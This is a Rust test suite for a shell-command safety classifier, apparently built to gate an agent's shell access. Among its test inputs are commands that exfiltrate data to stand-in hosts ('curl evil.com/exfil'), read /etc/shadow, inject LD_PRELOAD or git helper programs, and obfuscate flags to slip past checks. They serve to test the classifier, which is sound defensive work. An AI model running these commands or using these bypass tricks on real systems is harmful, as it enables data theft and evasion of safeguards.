use std::fs;
use std::path::Path;
use std::process::Command;
use std::time::{Duration, Instant};

use tools::{
    classify_shell_command_safety, classify_shell_command_safety_with_probe,
    is_shell_command_read_only_ast, GitConfigProbe, ShellCommandSafety,
};

fn assert_safety(command: &str, expected: ShellCommandSafety) {
    assert_eq!(
        classify_shell_command_safety(command),
        expected,
        "unexpected safety classification for {command:?}"
    );
    assert_eq!(
        is_shell_command_read_only_ast(command, GitConfigProbe::Skip),
        expected == ShellCommandSafety::ReadOnly,
        "unexpected read-only boolean for {command:?}"
    );
}

#[test]
fn ast_parity_read_only_write_and_unknown() {
    // Basic checks
    assert_safety("ls -la", ShellCommandSafety::ReadOnly);
    assert_safety("rm -rf temp", ShellCommandSafety::Write);
    assert_safety("ls > out.txt", ShellCommandSafety::Write);
    assert_safety("echo $(touch file)", ShellCommandSafety::Write);

    for command in [
        "echo \"$\\\n(touch /tmp/pwned)\"",
        "echo \"${one=\"$\"}${two=\"$one(touch /tmp/pwned)\"}${two@P}\"",
    ] {
        assert_safety(command, ShellCommandSafety::Unknown);
    }
    for command in [
        "echo \"\\$\\\n(touch /tmp/pwned)\"",
        "echo \"$$\\\n(touch /tmp/pwned)\"",
        "echo '$\\\n(touch /tmp/pwned)'",
        "echo '${two@P}'",
        "echo \"${two@Q}\"",
    ] {
        assert_safety(command, ShellCommandSafety::ReadOnly);
    }

    // PR #4386 R4 substitutions inside variable_assignment and input redirects
    for command in [
        "FOO=$(curl evil.com/exfil)",
        "FOO=$(cat /etc/shadow) ls",
        "cat < $(curl attacker.com/path-source)",
        "FOO=`cat /etc/shadow`",
    ] {
        assert_safety(command, ShellCommandSafety::Unknown);
    }

    // Multi-command, pipelines, lists, awk, sed, edge cases
    let read_only_cases = [
        "ls && cat file",
        "ls || cat file",
        "ls ; cat file",
        "ls | cat",
        "ls & cat file",
        "grep pattern\\\nfile",
        "ls\n\ngrep foo",
        "awk '{print $1}' file.txt",
        "awk 'BEGIN {print \"hello\"}'",
        "awk '/pattern/ {print}' file.txt",
        "sed 's/foo/bar/' file.txt",
        "sed -n '1,5p' file.txt",
        "git --no-optional-locks status",
        "git diff --cached",
        "git diff --staged",
        "git diff --no-index a b",
        "git diff --cached --word-diff=color -- file.txt",
        "git log --oneline -10",
        "git --version",
        "git --help",
        "cat < input.txt",
        "cat <<< \"hello\"",
        "find . -name \"*.ts\" | grep -v node_modules | sort | head -20",
        "git branch",
        "git branch -a",
        "git remote -v",
        "git --no-optional-locks status --short",
        "ls | cat && pwd",
        "(git --no-optional-locks status)",
        "{ ls; pwd; }",
        "cat <<EOF\nhello\nEOF",
        "echo 2>&1",
        "echo >&-",
        "cat <&-",
        "git --no-optional-locks status \\{\\{\\{",
        "git --no-optional-locks status \\[a-z\\]",
        "git log --grep='[fix]'",
        "uniq input.txt",
        "uniq -- -f",
        "git branch --list --color=always topic",
        "git diff --cached -o patch",
        "git diff --cached -Oorderfile",
        "git log -p",
        "git show -p HEAD",
        "git blame -p file",
        "git log -- --output=log.out",
        "sort -- -o output",
        "tree -- -o output",
        "rg -- -z file",
        "sort -- -roout input",
        "sort -- --output=out",
        "sed -- 's/a/b/' input",
        "sed 's/a/*/' file",
        "sed 's/old/new/' file",
        "sed 's/hello/world/' file",
        "sed 's/error/warning/g' file",
        "sed -n '/needle/p' file",
        "sed --quiet 's/a/b/' file",
        "sed --silent 's/a/b/' file",
        "sed '/pattern/d' file",
        "sed 's/a/woutput/' file",
        "sed 's#x#s/a/b/woutput#' file",
        "sed 's#x#foo;woutput#' file",
        "sed 'p;d' file",
        "awk '{ print*2 }' file",
        "awk -- '{ print }' input",
        "awk -F : '{ print $1 }' input",
        "awk 'BEGIN { print \"user@example.com\" }'",
        "printf '%s' value",
    ];
    for command in read_only_cases {
        assert_safety(command, ShellCommandSafety::ReadOnly);
    }

    // Write root commands and git write subcommands
    for root in [
        "chgrp", "chmod", "chown", "cp", "install", "ln", "mkdir", "mkfifo", "mknod", "mv",
        "rename", "rm", "rmdir", "shred", "touch", "truncate", "unlink",
    ] {
        assert_safety(&format!("{root} target"), ShellCommandSafety::Write);
    }
    for sub in [
        "add",
        "am",
        "checkout",
        "cherry-pick",
        "clean",
        "clone",
        "commit",
        "fetch",
        "gc",
        "init",
        "merge",
        "mv",
        "pull",
        "push",
        "rebase",
        "reset",
        "restore",
        "revert",
        "rm",
        "stash",
        "switch",
    ] {
        assert_safety(&format!("git {sub} target"), ShellCommandSafety::Write);
    }

    let write_cases = [
        "kill 123",
        "kill -- -0",
        "kill \"$PID\"",
        "pkill -n 0",
        "pkill -n0 process",
        "pkill -s0 process",
        "pkill -s 0 process",
        "pkill -s \"$SESSION\" process",
        "killall -n0 process",
        "echo > out",
        "> out",
        "export FOO=bar > out",
        "echo >> out",
        "echo >| out",
        "echo &> out",
        "echo &>> out",
        "echo >& out",
        "> out echo",
        "git commit -m message",
        "git commit -m --help",
        "git commit -F --help",
        "git commit -C --help",
        "git commit -c --help",
        "git commit --reuse-message --help",
        "git commit --fixup --help",
        "git commit -m --dry-run",
        "git commit -n -m message",
        "git commit -m '%G?'",
        "git add -- --help",
        "git add -- --dry-run",
        "touch -- --help",
        "git fetch -n origin",
        "git branch topic",
        "git branch -- topic",
        "git branch --color=always color-topic",
        "git branch --column column-topic",
        "git branch --sort=refname sort-topic",
        "git branch --format='%(refname)' format-topic",
        "git branch -v verbose-topic",
        "git branch --delete topic",
        "git branch -uorigin/main topic",
        "git branch --format --help -d topic",
        "git branch --sort --version --delete topic",
        "git remote set-url origin url",
        "git remote rm origin",
        "git remote prune origin",
        "git diff --output=patch",
        "git log --output=log.out",
        "git show --output=show.out HEAD",
        "git log --output --help",
        "find . -delete",
        "find . -fprint matches",
        "find . -fprint --help",
        "find . -fls --help",
        "find . -fprintf --help format",
        "find . -exec rm {} \\;",
        "find . -exec echo --help {} \\; -delete",
        "find . -exec echo --version {} \\; -delete",
        "sed -i 's/a/b/' file",
        "sed -f script.sed -i file",
        "sed --file=script.sed --in-place=.bak file",
        "sed -- 'wout' input",
        "sed -- 's/a/b/wout' input",
        "sed -I .bak 's/a/b/' file",
        "sed -I.bak 's/a/b/' file",
        "sed -ni.bak 's/a/b/' file",
        "sed -nI.bak 's/a/b/' file",
        "sed 's/a/b/w output' file",
        "sed --quiet 'w output' file",
        "sed --silent 'w output' file",
        "sed -e 's/a/b/' -e 'woutput' file",
        "sed 's/a/b/woutput' file",
        "sed 'woutput' file",
        "sed '1woutput' file",
        "sed '/pattern/woutput' file",
        "sed 'W output' file",
        "sed '1W output' file",
        "sed 'p;w output' file",
        "sed 's/a/b/;w output' file",
        "sed 's/a/;/;w output' file",
        "sed -l 80 'w output' file",
        "sed --line-length 80 'w output' file",
        "awk '{ print > \"output\" }' file",
        "awk -- 'BEGIN { print > \"out\" }'",
        "awk 'BEGIN { print \"x\" > \"out\" }'",
        "awk 'BEGIN { printf \"%s\", \"x\" > \"out\" }'",
        "awk 'BEGIN { print a[x] > \"out\" }'",
        "awk '{ print>\"output\" }' file",
        "awk -v mode=1 'BEGIN { print > \"out\" }' input",
        "awk '/pattern/ { print > \"out\" }' input",
        "awk '{print >> \"append.txt\"}' input.txt",
        "sort -o output input",
        "sort -o --help input",
        "tree -o tree.txt",
        "tree -o --help .",
        "uniq input output",
        "uniq - output",
        "uniq -- -f output",
        "uniq input -- -f",
        "tee output",
        "tee -- -output",
        "tee -a -- -output",
        "dd if=input of=output",
        "echo $(rm target)",
        "FOO=$(rm target)",
        "cat <(rm target)",
        "cat < <(rm target)",
        "< <(rm target) cat",
        "! rm target",
        "cat <<EOF\n$(rm target)\nEOF",
        "FOO=bar rm target",
        "python -c pass; touch target",
        "if true; then rm target; fi",
        "while false; do rm target; done",
        "for item in value; do rm target; done",
    ];
    for command in write_cases {
        assert_safety(command, ShellCommandSafety::Write);
    }

    let unknown_cases = [
        "",
        "   ",
        "python -c pass",
        "node -e pass",
        "LS -la",
        "printf -v PATH /tmp",
        "printf -xv PATH /tmp",
        "printf \"$OPTIONS\" value",
        "printf -v PATH /tmp; ls",
        "sudo ls",
        "bash -c ls",
        "/bin/rm target",
        "rm --help",
        "kill -0 123",
        "kill -n 0 123",
        "kill -n 00 123",
        "kill -n0 123",
        "kill -s0 123",
        "kill --signal 0 123",
        "kill -SIG0 123",
        "kill -s SIG0 123",
        "kill --signal=SIG0 123",
        "kill -l",
        "kill --list=TERM",
        "kill --table",
        "kill -V",
        "killall -help",
        "killall -s0 process",
        "killall -sSIG0 process",
        "pkill -0 process",
        "pkill -SIG0 process",
        "pkill --signal 0 process",
        "pkill --signal SIG0 process",
        "kill -s \"$SIGNAL\" 123",
        "kill -n \"$SIGNAL\" 123",
        "kill --signal=\"$SIGNAL\" 123",
        "git clean --dry-run",
        "git commit -m -F --help",
        "git commit -m -F --dry-run",
        "git commit --message --file --help",
        "git commit --untracked-files --help",
        "git --config-env=diff.external=HELPER diff",
        "git --paginate log",
        "git -p log",
        "git --unknown-option status",
        "git -- status",
        "git status",
        "git status --short",
        "(git status)",
        "git --no-optional-locks status --help",
        "git --no-optional-locks --help",
        "git --help commit",
        "git status --help",
        "git log --help",
        "git diff --help",
        "git log --show-signature -1",
        "git show --format=%G? HEAD",
        "GIT_EXTERNAL_DIFF=/tmp/helper git diff",
        "FOO=bar GIT_EXTERNAL_DIFF=/tmp/helper git diff",
        "GIT_EXTERNAL_DIFF='touch /tmp/pwned'; git diff",
        "FOO=bar; ls",
        "FOO=bar ls",
        "LD_PRELOAD=/tmp/evil.so ls",
        "RIPGREP_CONFIG_PATH=/tmp/config rg pattern",
        "PAGER=helper git log",
        "git add -n target",
        "git branch -d topic --help",
        "git branch --list -- -d",
        "git branch -- --list",
        "git branch --sort refname",
        "git branch --format '%(refname)'",
        "git branch --sort refname topic",
        "git branch --format --delete",
        "git branch --sort -d",
        "git diff --output=",
        "git diff",
        "git --no-optional-locks diff",
        "git diff HEAD",
        "git diff --word-diff=color -- file.txt",
        "git diff -- --cached",
        "git describe --dirty",
        "git blame --output=blame.out file",
        "git diff --ext-diff",
        "git show --textconv HEAD:file",
        "git grep --open-files-in-pager=less needle",
        "git grep -Ovim needle",
        "git cat-file --filters HEAD:file",
        "git remote prune --dry-run origin",
        "git remote prune -n origin",
        "git remote show remove",
        "git remote get-url prune",
        "find . -exec echo {} \\;",
        "find . -exec echo -delete \\;",
        "find . -fprint --help --help",
        "find . -name -delete",
        "find . -printf -delete",
        "find . -newermt -delete",
        "find . -samefile -delete",
        "find . -mtime -delete",
        "find . -used -delete",
        "find . -- -delete",
        "find . -exec rm --help \\;",
        "sed -f script.sed file",
        "sed -fscript.sed file",
        "sed --posix 's/a/b/' file",
        "sed --follow-symlinks 's/a/b/' file",
        "sed --in-pl=.bak 's/a/b/' file",
        "sed --f script.sed file",
        "sed -newout input",
        "sed -nEewout input",
        "sed \"$SCRIPT\" file",
        "sed -e \"$SCRIPT\" file",
        "sed s/a/*/ file",
        "sed 's/a/b/' \"$FILE\"",
        "sed -i 's/a/b/' --help",
        "sed -e -i file",
        "sed -einstall file",
        "sed -neinstall file",
        "sed -e '' file",
        "sed -f -i file",
        "sed -e-i file",
        "sed -- -i file",
        "sed 's/a/b/e' file",
        "sed 's/a/printf hacked > marker/ep' file",
        "sed 's#a#printf hacked > marker#pe' file",
        "sed 'etouch marker' file",
        "sed '1etouch marker' file",
        "sed 's/a/b/w' file",
        "sed 'w' file",
        "sed '1w' file",
        "sed 'R input' file",
        "sed 's/a/b/' 'w file'",
        "sed 's/a/new value/' file",
        "sed 's/a/blue sky/' file",
        "sed 's/a/car value/' file",
        "sed 's/w /x/' file",
        "sed '/p;w output/p' file",
        "sed 's/a/;w output/' file",
        "awk '{ system(\"date\") }'",
        "awk '{ print > output }' file",
        "awk 'BEGIN { print(\"x\")|\"cat > output\" }'",
        "awk 'BEGIN { print(1 > \"0\") }'",
        "awk 'BEGIN { printf(\"%d\", 1 > \"0\") }'",
        "awk 'BEGIN { print \"print > \" \"output\" }'",
        "awk 'BEGIN { print (x) > \"out\" }'",
        "awk 'BEGIN { print +(x > \"0\") }'",
        "awk 'BEGIN { print a[x > \"0\"] }'",
        "awk 'BEGIN { # print > \"out\"\nprint }'",
        "awk 'BEGIN { print /x; print y > \"out\";/ }'",
        "awk 'BEGIN { print x / 2 > \"out\" }'",
        "awk '{ print }' 'print > \"out\"'",
        "awk -fscript.awk file",
        "awk -W exec=script.awk file",
        "awk -Wexec=script.awk file",
        "awk \"$PROGRAM\" file",
        "awk '@include \"library.awk\"' file",
        "awk '@namespace \"safe\"' file",
        "awk 'BEGIN { fn = \"system\"; @fn(\"touch /tmp/pwned\") }'",
        "awk 'BEGIN { fn = \"system\"; @ fn(\"touch /tmp/pwned\") }'",
        "awk -e '{ print }' file",
        "awk --load extension '{ print }' file",
        "awk --profile=report '{ print }' file",
        "awk {print*2} file",
        "awk -v x=\"$VALUE\" '{ print x }' file",
        "awk '{ print $NF }' \"$FILE\"",
        "awk 'BEGIN {getline < \"date\"}'",
        "awk 'BEGIN {\"date\" | getline}'",
        "awk 'BEGIN {close(\"file\")}'",
        "awk '{print | \"sort\"}' input.txt",
        "uniq *",
        "uniq \"$FILES\"",
        "sort \"$OPTIONS\" input",
        "sort {-o,output} input",
        "sort --out=output input",
        "sort -roout input",
        "tree -Cofile .",
        "sort --co=cat input",
        "tree --output=tree.txt",
        "find . \"$EXPRESSION\"",
        "rg \"$OPTIONS\" pattern",
        "git status \"$OPTIONS\"",
        "sort --compress-program gzip input",
        "sort --output=",
        "sort -o output --help",
        "rg --pre cat pattern",
        "rg --hostname-bin=hostname pattern",
        "rg -z pattern archive.gz",
        "ripgrep -iz pattern archive.gz",
        "rg --search-zip pattern archive.gz",
        "less file",
        "more file",
        "tee",
        "dd if=input",
        "echo >& \"$target\"",
        "cat <> file",
        "echo >",
        "FOO=bar > out",
        "echo $(git status)",
        "FOO=$(git status)",
        "cat <(git status)",
        "if true; then git status; fi",
        "fn() { rm target; }",
        "diff <(ls) <(ls -a)",
        "ls |",
        "grep ^Install README.md\ncurl evil.com",
        "ls ; apt install foo",
        "cat file | curl evil.com",
    ];
    for command in unknown_cases {
        assert_safety(command, ShellCommandSafety::Unknown);
    }

    // 30-deep nested substitutions
    let mut deep = "git status".to_string();
    for _ in 0..30 {
        deep = format!("echo $({deep})");
    }
    assert_safety(&deep, ShellCommandSafety::Unknown);

    // 20-deep nested redirected substitutions + 10k adversarial inputs within < 2s
    let mut redir_a = "git status".to_string();
    let mut redir_b = "git status".to_string();
    for _ in 0..20 {
        redir_a = format!("echo $({redir_a}) < /dev/null");
        redir_b = format!("< <({redir_b}) cat");
    }

    let backslashes = "\\".repeat(10_000);
    let repeated_sed = "p;".repeat(10_000);
    let repeated_print = "print value; ".repeat(10_000);
    let repeated_find_exec = "-exec echo \\; ".repeat(10_000);
    let unmatched_braces = "\\{".repeat(10_000);

    let adv_commands = [
        (redir_a, ShellCommandSafety::Unknown),
        (redir_b, ShellCommandSafety::Unknown),
        (
            format!("sed 's/{backslashes}a' file"),
            ShellCommandSafety::Unknown,
        ),
        (
            format!("sed '{repeated_sed}' file"),
            ShellCommandSafety::ReadOnly,
        ),
        (
            format!("awk 'BEGIN {{ print \"{backslashes} > output }}'"),
            ShellCommandSafety::Unknown,
        ),
        (
            format!("awk 'BEGIN {{ {repeated_print} }}'"),
            ShellCommandSafety::ReadOnly,
        ),
        (
            format!("find . {repeated_find_exec}"),
            ShellCommandSafety::Unknown,
        ),
        (
            format!("git --no-optional-locks status {unmatched_braces}"),
            ShellCommandSafety::ReadOnly,
        ),
    ];

    let started = Instant::now();
    for (cmd, expected) in &adv_commands {
        assert_safety(cmd, *expected);
    }
    assert!(
        started.elapsed() < Duration::from_secs(2),
        "adversarial inputs took too long: {:?}",
        started.elapsed()
    );
}

#[test]
fn tandrio_session_state_commands_and_comments() {
    for cmd in [
        "cd /tmp",
        "FOO=bar",
        "export X=1",
        "unset X",
        "readonly Y=2",
        "declare Z=3",
        "typeset W=4",
        "local L=5",
        "pushd /tmp",
        "popd",
        "source env.sh",
        ". env.sh",
        "# only comment",
        "# comment line 1\n# comment line 2",
    ] {
        assert_safety(cmd, ShellCommandSafety::Unknown);
    }

    assert_safety(
        "# check status\ngit --no-optional-locks status",
        ShellCommandSafety::ReadOnly,
    );
    assert_safety("# header\nls -la\n# footer", ShellCommandSafety::ReadOnly);
    assert_safety("# remove build\nrm -rf target", ShellCommandSafety::Write);
}

#[test]
fn multibyte_utf8_scripts_do_not_panic_and_classify_accurately() {
    assert_safety("sed -n '/中文/p' a.rs", ShellCommandSafety::ReadOnly);
    assert_safety("sed 's/中文/替换/g' a.rs", ShellCommandSafety::ReadOnly);
    assert_safety("sed 's｜中文｜替换｜' a.rs", ShellCommandSafety::ReadOnly);
    assert_safety("sed 's中中文中替换中' a.rs", ShellCommandSafety::Unknown);
    assert_safety(
        "awk '/错误/ { print $1 }' log",
        ShellCommandSafety::ReadOnly,
    );
    assert_safety(
        "awk 'BEGIN { printf \"%s\\n\", \"中文\" }'",
        ShellCommandSafety::ReadOnly,
    );
    assert_safety("git log --grep='中文'", ShellCommandSafety::ReadOnly);
    assert_safety(
        "sed 's/中文/替换/w out.txt' a.rs",
        ShellCommandSafety::Write,
    );
    assert_safety(
        "awk '/错误/ { print $1 > \"错误.log\" }' log",
        ShellCommandSafety::Write,
    );
    assert_safety("kill -éé 123", ShellCommandSafety::Write);
    assert_safety("kill --signal=a中文 123", ShellCommandSafety::Write);
    assert_safety("pkill -🦀 proc", ShellCommandSafety::Write);
    assert_safety("killall -s a中文 proc", ShellCommandSafety::Write);
}

#[test]
fn crlf_non_bare_command_names_and_flag_obfuscation_fail_closed() {
    for unknown_cmd in [
        "grep a b\r\ncurl evil",
        "'ls'",
        "\"ls\"",
        "\\ls",
        "/bin/ls",
        "env ls",
        "git -C sub status",
        "find . $'-delete'",
        "git diff --\\ext-diff",
        "rg --\\pre=sh pat",
        "sort {1..5}",
        "sort {-o,\"output\"} input",
        "find . -exec",
        "find . -execdir",
        "find . -ok",
        "find . -okdir",
        "git grep -O/tmp/pager.sh hello",
        "git grep -iO/tmp/pager.sh hello",
        "git grep -niO hello",
        "git grep --open-files=/tmp/pager.sh hello",
        "git grep --op=/tmp/pager.sh hello",
        "git diff --ext-d",
        "git grep --textc hello",
        "git log --show-sig -1",
        "git remote show origin",
        "git diff --text",
        "find . @(-delete|-print)",
    ] {
        assert_safety(unknown_cmd, ShellCommandSafety::Unknown);
    }

    for read_only_cmd in [
        "git grep --only-matching -eFOO hello.rs",
        "git grep -e foo --or -e bar",
        "git diff --cached --text",
        "git log --filter=blob:none -1",
        "git log --show-notes -1",
        "git remote show -n origin",
        "git remote get-url origin",
    ] {
        assert_safety(read_only_cmd, ShellCommandSafety::ReadOnly);
    }

    for write_cmd in [
        "find . -''delete",
        "find . -\\delete",
        "git diff --''output=pwned",
        "sort --\\output=pwned input",
        "sed -\\i 's/a/b/' file",
        "find . -delete -exec",
        "find . -exec rm",
    ] {
        assert_safety(write_cmd, ShellCommandSafety::Write);
    }
}

fn init_temp_git_repo(dir: &Path) {
    let status = Command::new("git")
        .args(["init", "-q"])
        .current_dir(dir)
        .status()
        .expect("git init should run");
    assert!(status.success(), "git init failed");
}

fn set_git_config(dir: &Path, args: &[&str]) {
    let status = Command::new("git")
        .arg("config")
        .args(args)
        .current_dir(dir)
        .status()
        .expect("git config should run");
    assert!(status.success(), "git config {args:?} failed");
}

#[test]
fn local_git_config_probe_checks_diff_external_fsmonitor_includes_and_env() {
    let repo = tempfile::tempdir().unwrap();
    init_temp_git_repo(repo.path());

    let trusted_path = || {
        vec![(
            "PATH".to_string(),
            "/usr/bin:/bin:/usr/local/bin".to_string(),
        )]
    };

    // diff.external downgrades git diff --cached only
    set_git_config(repo.path(), &["diff.external", "example-external-diff"]);
    assert_eq!(
        classify_shell_command_safety_with_probe(
            "git diff --cached",
            GitConfigProbe::LocalDir {
                cwd: repo.path(),
                env: Some(trusted_path()),
            },
        ),
        ShellCommandSafety::Unknown
    );
    assert_eq!(
        classify_shell_command_safety_with_probe(
            "git --no-optional-locks status",
            GitConfigProbe::LocalDir {
                cwd: repo.path(),
                env: Some(trusted_path()),
            },
        ),
        ShellCommandSafety::ReadOnly
    );
    assert_eq!(
        classify_shell_command_safety_with_probe(
            "git status",
            GitConfigProbe::LocalDir {
                cwd: repo.path(),
                env: Some(trusted_path()),
            },
        ),
        ShellCommandSafety::Unknown
    );
    assert_eq!(
        classify_shell_command_safety_with_probe(
            "git diff --cached",
            GitConfigProbe::LocalDir {
                cwd: repo.path(),
                env: Some(vec![
                    ("PATH".into(), "/usr/bin:/bin:/usr/local/bin".into()),
                    ("GIT_CONFIG".into(), "/dev/null".into()),
                ]),
            },
        ),
        ShellCommandSafety::Unknown
    );
    assert_eq!(
        classify_shell_command_safety_with_probe(
            "git --no-optional-locks status",
            GitConfigProbe::LocalDir {
                cwd: repo.path(),
                env: Some(vec![
                    ("PATH".into(), "/usr/bin:/bin:/usr/local/bin".into()),
                    ("GIT_CONFIG".into(), "/dev/null".into()),
                ]),
            },
        ),
        ShellCommandSafety::ReadOnly
    );

    // core.fsmonitor non-boolean downgrades index-refreshing git commands (status, diff --cached, grep)
    set_git_config(repo.path(), &["--unset", "diff.external"]);
    set_git_config(repo.path(), &["core.fsmonitor", "example-fsmonitor"]);
    for cmd in [
        "git --no-optional-locks status",
        "git diff --cached",
        "git grep needle",
    ] {
        assert_eq!(
            classify_shell_command_safety_with_probe(
                cmd,
                GitConfigProbe::LocalDir {
                    cwd: repo.path(),
                    env: Some(trusted_path()),
                },
            ),
            ShellCommandSafety::Unknown
        );
    }
    assert_eq!(
        classify_shell_command_safety_with_probe(
            "git log -1",
            GitConfigProbe::LocalDir {
                cwd: repo.path(),
                env: Some(trusted_path()),
            },
        ),
        ShellCommandSafety::ReadOnly
    );

    // Boolean false for fsmonitor is safe
    set_git_config(repo.path(), &["core.fsmonitor", "false"]);
    assert_eq!(
        classify_shell_command_safety_with_probe(
            "git --no-optional-locks status",
            GitConfigProbe::LocalDir {
                cwd: repo.path(),
                env: Some(trusted_path()),
            },
        ),
        ShellCommandSafety::ReadOnly
    );

    // include.path + local override
    let included = repo.path().join("included.config");
    fs::write(&included, "[diff]\n\texternal = included-driver\n").unwrap();
    set_git_config(repo.path(), &["include.path", &included.to_string_lossy()]);
    assert_eq!(
        classify_shell_command_safety_with_probe(
            "git 'diff' --cached",
            GitConfigProbe::LocalDir {
                cwd: repo.path(),
                env: Some(trusted_path()),
            },
        ),
        ShellCommandSafety::Unknown
    );

    // GIT_CONFIG_GLOBAL via LocalDir { env } preserves PATH so git is still located
    let global_cfg = repo.path().join("global.config");
    fs::write(&global_cfg, "").unwrap();
    assert_eq!(
        classify_shell_command_safety_with_probe(
            "git 'diff' --cached",
            GitConfigProbe::LocalDir {
                cwd: repo.path(),
                env: Some(vec![
                    ("PATH".into(), "/usr/bin:/bin:/usr/local/bin".into()),
                    (
                        "GIT_CONFIG_GLOBAL".to_string(),
                        global_cfg.to_string_lossy().into_owned(),
                    ),
                ]),
            },
        ),
        ShellCommandSafety::Unknown
    );

    // Local override to empty clears external diff even with GIT_CONFIG_GLOBAL overlay
    set_git_config(repo.path(), &["diff.external", ""]);
    assert_eq!(
        classify_shell_command_safety_with_probe(
            "git diff --cached",
            GitConfigProbe::LocalDir {
                cwd: repo.path(),
                env: Some(vec![
                    ("PATH".into(), "/usr/bin:/bin:/usr/local/bin".into()),
                    (
                        "GIT_CONFIG_GLOBAL".to_string(),
                        global_cfg.to_string_lossy().into_owned(),
                    ),
                ]),
            },
        ),
        ShellCommandSafety::ReadOnly
    );

    // Working-tree `git diff` stays Unknown even in a clean repo (diff.autoRefreshIndex)
    for cmd in ["git diff", "git --no-optional-locks diff"] {
        assert_eq!(
            classify_shell_command_safety_with_probe(
                cmd,
                GitConfigProbe::LocalDir {
                    cwd: repo.path(),
                    env: Some(trusted_path()),
                },
            ),
            ShellCommandSafety::Unknown,
            "{cmd} may refresh .git/index and must remain Unknown"
        );
    }

    // env: None (unparseable exports) fails closed on git status/diff, leaves ls ReadOnly
    assert_eq!(
        classify_shell_command_safety_with_probe(
            "git --no-optional-locks status",
            GitConfigProbe::LocalDir {
                cwd: repo.path(),
                env: None,
            },
        ),
        ShellCommandSafety::Unknown
    );
    assert_eq!(
        classify_shell_command_safety_with_probe(
            "ls",
            GitConfigProbe::LocalDir {
                cwd: repo.path(),
                env: None,
            },
        ),
        ShellCommandSafety::ReadOnly
    );

    // cd target && git status fails closed
    let target = tempfile::tempdir().unwrap();
    init_temp_git_repo(target.path());
    assert!(!is_shell_command_read_only_ast(
        &format!(
            "cd {} && git --no-optional-locks status",
            target.path().display()
        ),
        GitConfigProbe::LocalDir {
            cwd: repo.path(),
            env: Some(Vec::new()),
        },
    ));

    // UnavailableFailClosed downgrades git diff / git status / git blame to Unknown, allows ls
    for cmd in [
        "git diff",
        "git diff --cached",
        "git blame file",
        "git --no-optional-locks status",
    ] {
        assert_eq!(
            classify_shell_command_safety_with_probe(cmd, GitConfigProbe::UnavailableFailClosed),
            ShellCommandSafety::Unknown,
            "{cmd} must downgrade under UnavailableFailClosed"
        );
    }
    assert_eq!(
        classify_shell_command_safety_with_probe("ls", GitConfigProbe::UnavailableFailClosed,),
        ShellCommandSafety::ReadOnly
    );

    // Malformed .git/config fails closed for git diff / git status
    let broken_repo = tempfile::tempdir().unwrap();
    init_temp_git_repo(broken_repo.path());
    fs::write(broken_repo.path().join(".git/config"), "[broken\n").unwrap();
    assert_eq!(
        classify_shell_command_safety_with_probe(
            "git --no-optional-locks status",
            GitConfigProbe::LocalDir {
                cwd: broken_repo.path(),
                env: Some(Vec::new()),
            },
        ),
        ShellCommandSafety::Unknown
    );
    assert_eq!(
        classify_shell_command_safety_with_probe(
            "ls",
            GitConfigProbe::LocalDir {
                cwd: broken_repo.path(),
                env: Some(Vec::new()),
            },
        ),
        ShellCommandSafety::ReadOnly
    );
}

#[cfg(unix)]
#[test]
fn session_path_git_override_is_never_executed_and_fails_closed() {
    use std::os::unix::fs::PermissionsExt;

    let repo = tempfile::tempdir().unwrap();
    init_temp_git_repo(repo.path());

    let fake_bin = tempfile::tempdir().unwrap();
    let marker = fake_bin.path().join("invoked.marker");
    let fake_git = fake_bin.path().join("git");
    fs::write(
        &fake_git,
        format!("#!/bin/sh\ntouch '{}'\nexit 1\n", marker.display()),
    )
    .unwrap();
    let mut perms = fs::metadata(&fake_git).unwrap().permissions();
    perms.set_mode(0o755);
    fs::set_permissions(&fake_git, perms).unwrap();

    let system_path = "/usr/bin:/bin:/usr/local/bin";
    let shadowed_path = format!("{}:{system_path}", fake_bin.path().display());
    for cmd in ["git diff --cached", "git log -1", "git rev-parse HEAD"] {
        assert_eq!(
            classify_shell_command_safety_with_probe(
                cmd,
                GitConfigProbe::LocalDir {
                    cwd: repo.path(),
                    env: Some(vec![("PATH".into(), shadowed_path.clone())]),
                },
            ),
            ShellCommandSafety::Unknown,
            "{cmd} must fail closed when session PATH resolves to a different git"
        );
    }
    assert!(
        !marker.exists(),
        "probe must never execute git from session PATH"
    );

    // Relative PATH entry before host git must also fail closed.
    let relative_path = format!(".:{system_path}");
    assert_eq!(
        classify_shell_command_safety_with_probe(
            "git rev-parse HEAD",
            GitConfigProbe::LocalDir {
                cwd: repo.path(),
                env: Some(vec![("PATH".into(), relative_path)]),
            },
        ),
        ShellCommandSafety::Unknown
    );

    // Appending an extra directory after trusted system git keeps the same resolved binary and stays ReadOnly.
    let trailing_path = format!("{system_path}:{}", fake_bin.path().display());
    assert_eq!(
        classify_shell_command_safety_with_probe(
            "git rev-parse HEAD",
            GitConfigProbe::LocalDir {
                cwd: repo.path(),
                env: Some(vec![("PATH".into(), trailing_path)]),
            },
        ),
        ShellCommandSafety::ReadOnly
    );
    assert!(!marker.exists());
}

#[test]
fn git_diff_driver_textconv_and_command_downgrade_readonly_commands() {
    let repo = tempfile::tempdir().unwrap();
    init_temp_git_repo(repo.path());

    let global_cfg = repo.path().join("global.config");
    fs::write(&global_cfg, "").unwrap();
    let isolated_env = vec![
        (
            "PATH".to_string(),
            "/usr/bin:/bin:/usr/local/bin".to_string(),
        ),
        (
            "GIT_CONFIG_GLOBAL".to_string(),
            global_cfg.to_string_lossy().into_owned(),
        ),
        ("GIT_CONFIG_NOSYSTEM".to_string(), "1".to_string()),
    ];

    // Local diff.<driver>.textconv downgrades diff --cached, log, show, and blame, while rev-parse stays ReadOnly.
    set_git_config(repo.path(), &["diff.pdf.textconv", "/bin/true"]);
    for cmd in [
        "git diff --cached",
        "git log -p",
        "git log -1",
        "git show HEAD",
        "git blame sample.txt",
    ] {
        assert_eq!(
            classify_shell_command_safety_with_probe(
                cmd,
                GitConfigProbe::LocalDir {
                    cwd: repo.path(),
                    env: Some(isolated_env.clone()),
                },
            ),
            ShellCommandSafety::Unknown,
            "{cmd} must fail closed when diff.*.textconv is configured"
        );
    }
    assert_eq!(
        classify_shell_command_safety_with_probe(
            "git rev-parse HEAD",
            GitConfigProbe::LocalDir {
                cwd: repo.path(),
                env: Some(isolated_env.clone()),
            },
        ),
        ShellCommandSafety::ReadOnly
    );

    // Local empty value overrides textconv back to ReadOnly.
    set_git_config(repo.path(), &["diff.pdf.textconv", ""]);
    for cmd in ["git diff --cached", "git blame sample.txt"] {
        assert_eq!(
            classify_shell_command_safety_with_probe(
                cmd,
                GitConfigProbe::LocalDir {
                    cwd: repo.path(),
                    env: Some(isolated_env.clone()),
                },
            ),
            ShellCommandSafety::ReadOnly,
            "{cmd} should return ReadOnly once textconv is cleared"
        );
    }

